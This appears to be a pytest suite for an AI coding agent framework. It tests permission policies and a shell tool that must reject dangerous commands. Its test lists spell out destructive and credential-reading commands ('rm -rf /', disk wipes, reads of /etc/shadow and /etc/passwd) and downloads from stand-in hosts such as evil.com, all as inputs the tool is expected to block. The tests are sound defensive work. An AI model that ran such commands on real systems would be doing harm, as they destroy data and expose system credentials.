"""Tests for security boundaries and permission enforcement."""

from pathlib import Path
from typing import Any

import pytest

from ai_core.agents.coding import CodingAgent
from ai_core.core.permission_manager import PermissionManager
from ai_core.memory.vector_store import VectorStore
from ai_core.models.manager import ModelManager
from ai_core.tools.registry import ToolDefinition, ToolExecutionContext, ToolRegistry


class FakeModelManager:
    """Fake model manager for testing."""

    def get_model_for_task(self, task_type: str) -> str:
        return "fake-model"

    def run_model(self, model_name: str, prompt: str, **kwargs: Any) -> str:
        # Return a minimal valid coding response
        return '{"actions": [{"action": "write", "path": "test.txt", "content": "test"}]}'


class TestCodingAgentPermissions:
    """Test that CodingAgent respects permission policies."""

    def test_coding_agent_respects_deny_policy(self, tmp_path: Path) -> None:
        """CodingAgent must fail when permission policy denies a tool."""
        workspace = tmp_path / "workspace"
        workspace.mkdir()
        (workspace / "existing.txt").write_text("old content")

        # Create permission manager with deny policy for update_file (edit_file maps to this)
        perm_file = tmp_path / "permissions.json"
        perm_file.write_text(
            """{
                "default_policy": "allow",
                "tools": {
                    "filesystem": {
                        "update_file": {"policy": "deny"}
                    }
                }
            }""",
            encoding="utf-8",
        )
        permission_manager = PermissionManager(path=perm_file)

        # Create coding agent with permission manager
        # Disable repository validation for permission policy tests
        # Use isolated database for test
        coding_agent = CodingAgent(
            model_manager=FakeModelManager(),  # type: ignore
            vector_store=VectorStore(db_path=tmp_path / "test_vectors.db", validate_on_index=False),
            permission_manager=permission_manager,
        )

        # Monkeypatch the run_model method to return an edit_file action
        def fake_run_model(model_name: str, prompt: str, **kwargs: Any) -> str:
            return '{"actions": [{"action": "edit_file", "file": "existing.txt", "content": "new content"}]}'

        coding_agent.model_manager.run_model = fake_run_model  # type: ignore

        # Execute step should fail due to deny policy
        result = coding_agent.execute_step(
            instruction="update the file",
            cwd=str(workspace),
            step_args={},
        )

        assert result.success is False
        assert "denied by permission policy" in str(result.error).lower()

    def test_coding_agent_respects_prompt_policy(self, tmp_path: Path) -> None:
        """CodingAgent must fail when permission policy requires approval (not yet supported)."""
        workspace = tmp_path / "workspace"
        workspace.mkdir()

        # Create permission manager with prompt policy for create_file
        perm_file = tmp_path / "permissions.json"
        perm_file.write_text(
            """{
                "default_policy": "allow",
                "tools": {
                    "filesystem": {
                        "create_file": {"policy": "prompt"}
                    }
                }
            }""",
            encoding="utf-8",
        )
        permission_manager = PermissionManager(path=perm_file)

        # Create coding agent with permission manager
        # Disable repository validation for permission policy tests
        # Use isolated database for test
        coding_agent = CodingAgent(
            model_manager=FakeModelManager(),  # type: ignore
            vector_store=VectorStore(db_path=tmp_path / "test_vectors.db", validate_on_index=False),
            permission_manager=permission_manager,
        )

        # Monkeypatch the run_model method to return a create_file action
        def fake_run_model(model_name: str, prompt: str, **kwargs: Any) -> str:
            return '{"actions": [{"action": "create_file", "file": "test.txt", "content": "content"}]}'

        coding_agent.model_manager.run_model = fake_run_model  # type: ignore

        # Execute step should fail because interactive approval is not yet supported
        result = coding_agent.execute_step(
            instruction="create a file",
            cwd=str(workspace),
            step_args={},
        )

        assert result.success is False
        assert "requires approval" in str(result.error).lower()

    def test_coding_agent_allows_with_allow_policy(self, tmp_path: Path) -> None:
        """CodingAgent should succeed when permission policy allows a tool."""
        workspace = tmp_path / "workspace"
        workspace.mkdir()

        # Create permission manager with allow policy
        perm_file = tmp_path / "permissions.json"
        perm_file.write_text(
            """{
                "default_policy": "allow",
                "tools": {
                    "filesystem": {
                        "write_file": {"policy": "allow"},
                        "create_file": {"policy": "allow"}
                    }
                }
            }""",
            encoding="utf-8",
        )
        permission_manager = PermissionManager(path=perm_file)

        # Create coding agent with permission manager
        # Disable repository validation for permission policy tests
        # Use isolated database for test
        coding_agent = CodingAgent(
            model_manager=FakeModelManager(),  # type: ignore
            vector_store=VectorStore(db_path=tmp_path / "test_vectors.db", validate_on_index=False),
            permission_manager=permission_manager,
        )

        # Monkeypatch the run_model method to return a create_file action
        def fake_run_model(model_name: str, prompt: str, **kwargs: Any) -> str:
            return '{"actions": [{"action": "create_file", "file": "test.txt", "content": "allowed content"}]}'

        coding_agent.model_manager.run_model = fake_run_model  # type: ignore

        # Execute step should succeed
        result = coding_agent.execute_step(
            instruction="create a file",
            cwd=str(workspace),
            step_args={},
        )

        # Result should succeed (or at least not fail due to permissions)
        # Note: May fail for other reasons like model output parsing, but not permissions
        if not result.success:
            # If it failed, it should NOT be due to permission denial
            assert "denied by permission policy" not in str(result.error).lower()
            assert "requires approval" not in str(result.error).lower()

    def test_coding_agent_without_permission_manager_allows_all(self, tmp_path: Path) -> None:
        """CodingAgent without permission_manager should not enforce policies."""
        workspace = tmp_path / "workspace"
        workspace.mkdir()

        # Create coding agent WITHOUT permission manager
        # Disable repository validation for permission policy tests
        # Use isolated database for test
        coding_agent = CodingAgent(
            model_manager=FakeModelManager(),  # type: ignore
            vector_store=VectorStore(db_path=tmp_path / "test_vectors.db", validate_on_index=False),
            permission_manager=None,
        )

        # Monkeypatch the run_model method to return a create_file action
        def fake_run_model(model_name: str, prompt: str, **kwargs: Any) -> str:
            return '{"actions": [{"action": "create_file", "file": "test.txt", "content": "content"}]}'

        coding_agent.model_manager.run_model = fake_run_model  # type: ignore

        # Execute step should not fail due to permissions
        result = coding_agent.execute_step(
            instruction="create a file",
            cwd=str(workspace),
            step_args={},
        )

        # Should not fail due to permission errors
        if not result.success:
            assert "denied by permission policy" not in str(result.error).lower()
            assert "requires approval" not in str(result.error).lower()



class TestShellSecurityPolicy:
    """Test shell timeout and command policy enforcement."""

    def test_shell_command_enforces_timeout(self, tmp_path: Path) -> None:
        """Shell commands must respect timeout setting."""
        from ai_core.tools.shell import ShellTimeoutError, run_shell_command
        import time

        # Try to run a command that sleeps longer than the timeout
        # Note: This test uses the configured timeout (30s by default)
        # We'll create a command that should timeout
        with pytest.raises(ShellTimeoutError) as exc_info:
            # Sleep for 35 seconds, which exceeds the 30-second default timeout
            run_shell_command(["python", "-c", "import time; time.sleep(35)"])

        assert "timeout" in str(exc_info.value).lower()
        assert exc_info.value.timeout_seconds > 0

    def test_shell_command_rejects_dangerous_patterns(self) -> None:
        """Shell commands must reject dangerous patterns."""
        from ai_core.tools.shell import ShellPolicyViolation, run_shell_command

        dangerous_commands = [
            (["rm", "-rf", "/"], "delete root filesystem"),
            (["mkfs", "/dev/sda"], "format filesystem"),
            (["dd", "if=/dev/zero", "of=/dev/sda"], "wipe disk"),
            (["curl", "http://malicious.com"], "network access"),
            (["wget", "http://evil.com/script"], "network access"),
        ]

        for command, expected_reason_fragment in dangerous_commands:
            with pytest.raises(ShellPolicyViolation) as exc_info:
                run_shell_command(command)
            assert expected_reason_fragment.lower() in str(exc_info.value).lower()

    def test_shell_command_rejects_critical_system_paths(self) -> None:
        """Shell commands must reject access to critical system paths."""
        from ai_core.tools.shell import ShellPolicyViolation, run_shell_command

        critical_path_commands = [
            ["cat", "/etc/passwd"],
            ["vi", "/etc/shadow"],
            ["rm", "/boot/vmlinuz"],
            ["nano", "/etc/sudoers"],
            ["echo", "bad", ">", "/etc/fstab"],
        ]

        for command in critical_path_commands:
            with pytest.raises(ShellPolicyViolation) as exc_info:
                run_shell_command(command)
            assert "critical system path" in str(exc_info.value).lower()

    def test_shell_command_accepts_safe_commands(self, tmp_path: Path) -> None:
        """Shell commands should accept safe operations."""
        from ai_core.tools.shell import run_shell_command
        import sys

        workspace = tmp_path / "workspace"
        workspace.mkdir()

        # Use Python for cross-platform compatibility
        result = run_shell_command([sys.executable, "-c", "print('hello world')"])
        assert "hello world" in result.lower()

        # List directory (safe operation) - use Python for cross-platform
        result = run_shell_command([sys.executable, "-c", "import os; print(os.listdir('.'))"], cwd=str(workspace))
        # Should succeed without error

    def test_shell_command_rejects_empty_command(self) -> None:
        """Shell tool must reject empty commands."""
        from ai_core.tools.shell import ShellPolicyViolation, run_shell_command

        with pytest.raises(ShellPolicyViolation) as exc_info:
            run_shell_command([])
        assert "empty command" in str(exc_info.value).lower()

    def test_shell_command_via_tool_registry(self, tmp_path: Path) -> None:
        """Shell command security should work through tool registry."""
        from ai_core.tools.register_tools import build_tool_registry
        from ai_core.tools.registry import ToolExecutionContext
        import sys

        workspace = tmp_path / "workspace"
        workspace.mkdir()
        registry = build_tool_registry()

        # Test dangerous command through registry
        result = registry.execute(
            "run_shell_command",
            {"command": ["rm", "-rf", "/"]},
            ToolExecutionContext(cwd=str(workspace)),
        )
        assert result.success is False
        assert "policy violation" in str(result.error).lower()

        # Test safe command through registry - use Python for cross-platform
        result = registry.execute(
            "run_shell_command",
            {"command": [sys.executable, "-c", "print('test')"]},
            ToolExecutionContext(cwd=str(workspace)),
        )
        assert result.success is True
